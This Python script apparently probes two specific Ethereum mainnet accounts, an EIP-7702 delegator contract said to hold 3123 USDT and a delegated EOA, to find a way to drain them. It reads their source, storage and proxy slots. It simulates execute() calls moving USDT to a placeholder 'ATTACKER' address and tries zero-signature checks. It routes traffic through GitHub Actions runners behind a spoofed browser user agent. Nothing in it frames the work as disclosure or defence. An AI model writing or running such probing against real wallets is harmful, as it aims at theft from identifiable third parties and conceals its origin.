#!/usr/bin/env python3
"""Intent 140494: deep-dive on 0x63c0c19a (EIP7702StatelessDeleGator impl, 3123 USDT)
and 0x43b18f8f (EOA 7702-delegated to same code) via GitHub Actions runner egress."""
import json, os, time, urllib.request, urllib.error, hashlib

OUT_DIR = "results-140494"
OUT_JSON = os.path.join(OUT_DIR, "probe5_140494.json")
SUM_TXT = os.path.join(OUT_DIR, "summary-140494.txt")
A = "0x63c0c19a282a1b52b07dd5a65b58948a07dae32b"
B = "0x43b18f8fb488e30d524757d78da1438881d1aaaa"
ATTACKER = "0x0000000000000000000000000000000000001111"
USDT = "0xdac17f958d2ee523a2206206994597c13d831ec7"
RPC_HOSTS = [
    "https://ethereum.publicnode.com",
    "https://cloudflare-eth.com",
    "https://eth.drpc.org",
    "https://mainnet.gateway.tenderly.co",
    "https://eth-mainnet.public.blastapi.io",
]
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
sumlines = []
req_id = [0]

def log(s):
    print(s, flush=True)
    sumlines.append(s)

def http(url, data=None, timeout=45, headers=None):
    h = {"User-Agent": UA, "Accept": "application/json,*/*"}
    if headers: h.update(headers)
    if data is not None:
        h["Content-Type"] = "application/json"
    try:
        with urllib.request.urlopen(urllib.request.Request(url, data=data, headers=h), timeout=timeout) as r:
            raw = r.read().decode("utf-8", "replace")
            return {"http": r.status, "raw": raw, "raw_len": len(raw)}
    except urllib.error.HTTPError as e:
        try: raw = e.read().decode("utf-8", "replace")
        except Exception: raw = ""
        return {"http": e.code, "raw": raw[:200000], "raw_len": len(raw)}
    except Exception as e:
        return {"error": repr(e)[:300]}

def keccak256(data: bytes) -> bytes:
    RC = [0x0000000000000001,0x0000000000008082,0x800000000000808A,0x8000000080008000,0x000000000000808B,0x0000000080000001,0x8000000080008081,0x8000000000008009,0x000000000000008A,0x0000000000000088,0x0000000080008009,0x000000008000000A,0x000000008000808B,0x800000000000008B,0x8000000000008089,0x8000000000008003,0x8000000000008002,0x8000000000000080,0x000000000000800A,0x800000008000000A,0x8000000080008081,0x8000000000008080,0x0000000080000001,0x8000000080008008]
    ROT = [[0,36,3,41,18],[1,44,10,45,2],[62,6,43,15,61],[28,55,25,21,56],[27,20,39,8,14]]
    M = (1 << 64) - 1
    def rol(x, n): return ((x << n) | (x >> (64 - n))) & M
    rate = 136
    data = bytearray(data) + b"\x01"
    while len(data) % rate != 0: data.append(0)
    data[-1] |= 0x80
    st = [[0] * 5 for _ in range(5)]
    for off in range(0, len(data), rate):
        block = data[off:off + rate]
        for i in range(rate // 8):
            x, y = i % 5, i // 5
            st[x][y] ^= int.from_bytes(block[i*8:(i+1)*8], "little")
        for rnd in range(24):
            C = [st[x][0] ^ st[x][1] ^ st[x][2] ^ st[x][3] ^ st[x][4] for x in range(5)]
            D = [C[(x - 1) % 5] ^ rol(C[(x + 1) % 5], 1) for x in range(5)]
            for x in range(5):
                for y in range(5): st[x][y] ^= D[x]
            B = [[0] * 5 for _ in range(5)]
            for x in range(5):
                for y in range(5): B[y][(2 * x + 3 * y) % 5] = rol(st[x][y], ROT[x][y])
            for x in range(5):
                for y in range(5): st[x][y] = B[x][y] ^ ((~B[(x + 1) % 5][y]) & B[(x + 2) % 5][y])
            st[0][0] ^= RC[rnd]
    outb = bytearray()
    for i in range(4):
        outb += st[i % 5][i // 5].to_bytes(8, "little")
    return bytes(outb[:32])

def sel(sig): return "0x" + keccak256(sig.encode())[:4].hex()
def w(x): return "%064x" % int(x)
def enc_addr(a): return w(int(a, 16))
def pad_bytes(b):
    n = (len(b) + 31) // 32 * 32
    return (b + b"\x00" * (n - len(b))).hex()

def rpc(method, params, hosts=None):
    hosts = hosts or RPC_HOSTS
    last = None
    for h in hosts:
        req_id[0] += 1
        body = json.dumps({"jsonrpc": "2.0", "id": req_id[0], "method": method, "params": params}).encode()
        r = http(h, data=body, timeout=25)
        if "raw" in r and r.get("raw", "").lstrip().startswith("{"):
            try:
                jj = json.loads(r["raw"])
                if "result" in jj:
                    return {"host": h, "result": jj["result"], "error": None}
                return {"host": h, "result": None, "error": jj.get("error")}
            except Exception:
                pass
        last = r
    return {"host": None, "result": None, "error": last}

def eth_call(to, data, frm=None, value=None, hosts=None):
    obj = {"to": to, "data": data}
    if frm: obj["from"] = frm
    if value: obj["value"] = value
    return rpc("eth_call", [obj, "latest"], hosts)

def canon_type(t):
    if t.get("type", "").startswith("tuple"):
        inner = ",".join(canon_type(c) for c in t.get("components", []))
        return "(" + inner + ")" + t.get("type", "")[5:]
    return t.get("type", "")

def abi_selector(item):
    sig = item["name"] + "(" + ",".join(canon_type(i) for i in item.get("inputs", [])) + ")"
    return sig, sel(sig)

def main():
    os.makedirs(OUT_DIR, exist_ok=True)
    out = {"intent": 140494, "generated_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}

    r = http("https://sourcify.dev/server/v2/contract/1/%s?fields=all" % A, timeout=60)
    out["sourcify_A_http"] = r.get("http")
    out["sourcify_A_len"] = len(r.get("raw", ""))
    if r.get("raw"):
        with open(os.path.join(OUT_DIR, "sourcify_A.json"), "w") as f:
            f.write(r["raw"])
    log("SOURCIFY_A http=%s len=%s" % (r.get("http"), out["sourcify_A_len"]))
    abi = []
    funcs = []
    try:
        sj = json.loads(r["raw"])
        out["sourcify_match"] = sj.get("match")
        out["sourcify_verifiedAt"] = sj.get("verifiedAt")
        out["sourcify_compilation"] = {k: (sj.get("compilation") or {}).get(k) for k in ("name", "compilerVersion", "fullyQualifiedName")}
        out["sourcify_deployment"] = sj.get("deployment")
        out["sourcify_proxyResolution"] = sj.get("proxyResolution")
        out["sourcify_sources"] = list((sj.get("sources") or {}).keys())
        abi = sj.get("abi") or []
        sl = sj.get("storageLayout")
        out["sourcify_storageLayout"] = sl.get("storage") if isinstance(sl, dict) else sl
        log("SOURCIFY match=%s verified=%s comp=%s sources=%d abi=%d" % (sj.get("match"), sj.get("verifiedAt"), out["sourcify_compilation"], len(out["sourcify_sources"]), len(abi)))
        log("SOURCIFY deployment=" + json.dumps(sj.get("deployment"))[:400])
        for k, v in (sj.get("sources") or {}).items():
            c = v.get("content") if isinstance(v, dict) else v
            log("SOURCE %s len=%d sha256=%s" % (k, len(c or ""), hashlib.sha256((c or "").encode()).hexdigest()[:16]))
    except Exception as e:
        log("sourcify parse err %r" % e)

    for it in abi:
        if isinstance(it, dict) and it.get("type") == "function":
            s, x = abi_selector(it)
            funcs.append({"sig": s, "selector": x, "stateMutability": it.get("stateMutability"), "inputs": it.get("inputs"), "outputs": it.get("outputs")})
    out["abi_functions"] = funcs
    log("ABI_FUNCS " + " | ".join("%s %s %s" % (f["selector"], f["sig"], f["stateMutability"]) for f in funcs))

    out["acct"] = {}
    for a in (A, B):
        rec = {}
        rec["code"] = rpc("eth_getCode", [a, "latest"])
        rec["balance"] = rpc("eth_getBalance", [a, "latest"])
        rec["txcount"] = rpc("eth_getTransactionCount", [a, "latest"])
        code = rec["code"].get("result") or ""
        rec["code_sha256"] = hashlib.sha256(code.encode()).hexdigest()
        log("ACCT %s balance=%s txcount=%s code_len=%d code_head=%s" % (a, rec["balance"].get("result"), rec["txcount"].get("result"), len(code), code[:110]))
        stor = {}
        for i in range(0, 81):
            rr = rpc("eth_getStorageAt", [a, hex(i), "latest"])
            v = rr.get("result")
            if v and v != "0x" + "0" * 64:
                stor[hex(i)] = v
        special = {
            "eip1967_impl": "0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc",
            "eip1967_admin": "0xb53127684a568b3173ae13b9f8a6016e01967f8dbf8a1a6a8a7f2b0f1e5c6b5a",
            "eip1967_beacon": "0xa3f0ad74e5423aebfd80d3ef4346578335a9a72aeaee59ff6cb3582b35133d50",
        }
        for k, sl in special.items():
            rr = rpc("eth_getStorageAt", [a, sl, "latest"])
            stor[k] = rr.get("result")
        rec["storage_nonzero"] = stor
        log("STORAGE %s nonzero=%s" % (a, json.dumps(stor)[:800]))
        out["acct"][a] = rec

    out["abi_calls"] = {}
    for a in (A, B):
        res = {}
        for f in funcs:
            if f["inputs"]:
                continue
            if f["stateMutability"] not in ("view", "pure"):
                continue
            rr = eth_call(a, f["selector"], frm=ATTACKER)
            res[f["sig"] + " " + f["selector"]] = {"result": rr.get("result"), "error": rr.get("error")}
            time.sleep(0.08)
        out["abi_calls"][a] = res
        log("ABI_CALLS %s -> %s" % (a, json.dumps(res)[:1500]))

    imm = {}
    for a in (A, B):
        imm[a] = {}
        for sig in ("entryPoint()", "delegationManager()"):
            rr = eth_call(a, sel(sig))
            imm[a][sig] = {"result": rr.get("result"), "error": rr.get("error")}
            log("IMMUTABLE %s %s -> %s err=%s" % (a, sig, rr.get("result"), rr.get("error")))
    out["immutables"] = imm

    entrypoint = None
    delegation_manager = None
    try:
        r0 = imm[A]["entryPoint()"].get("result")
        if r0 and len(r0) >= 42:
            entrypoint = "0x" + r0[-40:]
    except Exception:
        pass
    try:
        r0 = imm[A]["delegationManager()"].get("result")
        if r0 and len(r0) >= 42:
            delegation_manager = "0x" + r0[-40:]
    except Exception:
        pass
    out["entryPoint_addr"] = entrypoint
    out["delegationManager_addr"] = delegation_manager
    log("ENTRYPOINT=%s DELEGATIONMANAGER=%s" % (entrypoint, delegation_manager))

    bal = {}
    for a in (A, B, ATTACKER):
        rr = eth_call(USDT, sel("balanceOf(address)") + enc_addr(a))
        bal[a] = rr.get("result")
        log("USDT balanceOf %s -> %s err=%s" % (a, rr.get("result"), rr.get("error")))
    out["usdt_balanceOf"] = bal
    if entrypoint:
        for a in (A, B):
            rr = eth_call(entrypoint, sel("balanceOf(address)") + enc_addr(a))
            log("EP balanceOf %s -> %s err=%s" % (a, rr.get("result"), rr.get("error")))
            rr2 = eth_call(entrypoint, sel("getNonce(address,uint192)") + enc_addr(a) + w(0))
            log("EP getNonce %s -> %s err=%s" % (a, rr2.get("result"), rr2.get("error")))
            out.setdefault("ep_deposit", {})[a] = rr.get("result")
            out.setdefault("ep_nonce", {})[a] = rr2.get("result")

    sims = {}
    transfer_data = sel("transfer(address,uint256)") + enc_addr(ATTACKER) + w(1000000)
    def enc_exec_struct(target, value, cd_hex):
        cd = bytes.fromhex(cd_hex[2:]) if cd_hex.startswith("0x") else b""
        return sel("execute((address,uint256,bytes))") + w(0x20) + enc_addr(target) + w(value) + w(0x60) + w(len(cd)) + pad_bytes(cd)
    def enc_exec_mode(target, value, cd_hex, mode="0x" + "00" * 32):
        cd = bytes.fromhex(cd_hex[2:]) if cd_hex.startswith("0x") else b""
        packed = bytes.fromhex(target[2:]) + int(value).to_bytes(32, "big") + cd
        return sel("execute(bytes32,bytes)") + mode[2:] + w(0x40) + w(len(packed)) + pad_bytes(packed)

    def do_sim(name, to, data, frm):
        rr = eth_call(to, data, frm=frm)
        sims[name] = {"to": to, "from": frm, "data_len": len(data), "result": rr.get("result"), "error": rr.get("error")}
        log("SIM %s to=%s from=%s -> result=%s err=%s" % (name, to, frm, (rr.get("result") or "")[:80], json.dumps(rr.get("error"))[:300]))
        time.sleep(0.1)

    exec_1usdt = enc_exec_struct(USDT, 0, transfer_data)
    for a in (A, B):
        do_sim("exec_struct_from_attacker_%s" % a[:10], a, exec_1usdt, ATTACKER)
        if entrypoint:
            do_sim("exec_struct_from_entrypoint_%s" % a[:10], a, exec_1usdt, entrypoint)
            do_sim("exec_struct_from_delegationManager_%s" % a[:10], a, exec_1usdt, delegation_manager or ATTACKER)
        do_sim("exec_mode_from_attacker_%s" % a[:10], a, enc_exec_mode(USDT, 0, transfer_data), ATTACKER)
        if entrypoint:
            do_sim("exec_mode_from_entrypoint_%s" % a[:10], a, enc_exec_mode(USDT, 0, transfer_data), entrypoint)
        isv = sel("isValidSignature(bytes32,bytes)") + w(0) + w(0x40) + w(65) + ("00" * 65) + ("00" * 31)
        do_sim("isValidSignature_zerosig_%s" % a[:10], a, isv, ATTACKER)
        si = sel("supportsInterface(bytes4)") + ("01ffc9a7" + "00" * 28)
        do_sim("supportsInterface_%s" % a[:10], a, si, ATTACKER)

    out["sims"] = sims

    try:
        dep = out.get("sourcify_deployment") or {}
        txh = dep.get("transactionHash") if isinstance(dep, dict) else None
        out["creation_txhash_sourcify"] = txh
        if txh:
            tx = rpc("eth_getTransactionByHash", [txh])
            out["creation_tx"] = tx
            tr = tx.get("result") or {}
            log("CREATION_TX sourcify tx=%s from=%s to=%s block=%s input_len=%d" % (txh, tr.get("from"), tr.get("to"), tr.get("blockNumber"), len(tr.get("input") or "")))
    except Exception as e:
        log("creation tx err %r" % e)

    out["generated_at_end"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(OUT_JSON, "w") as f:
        json.dump(out, f)
    with open(SUM_TXT, "w") as f:
        f.write("\n".join(sumlines) + "\n")
    log("DONE")

if __name__ == "__main__":
    main()
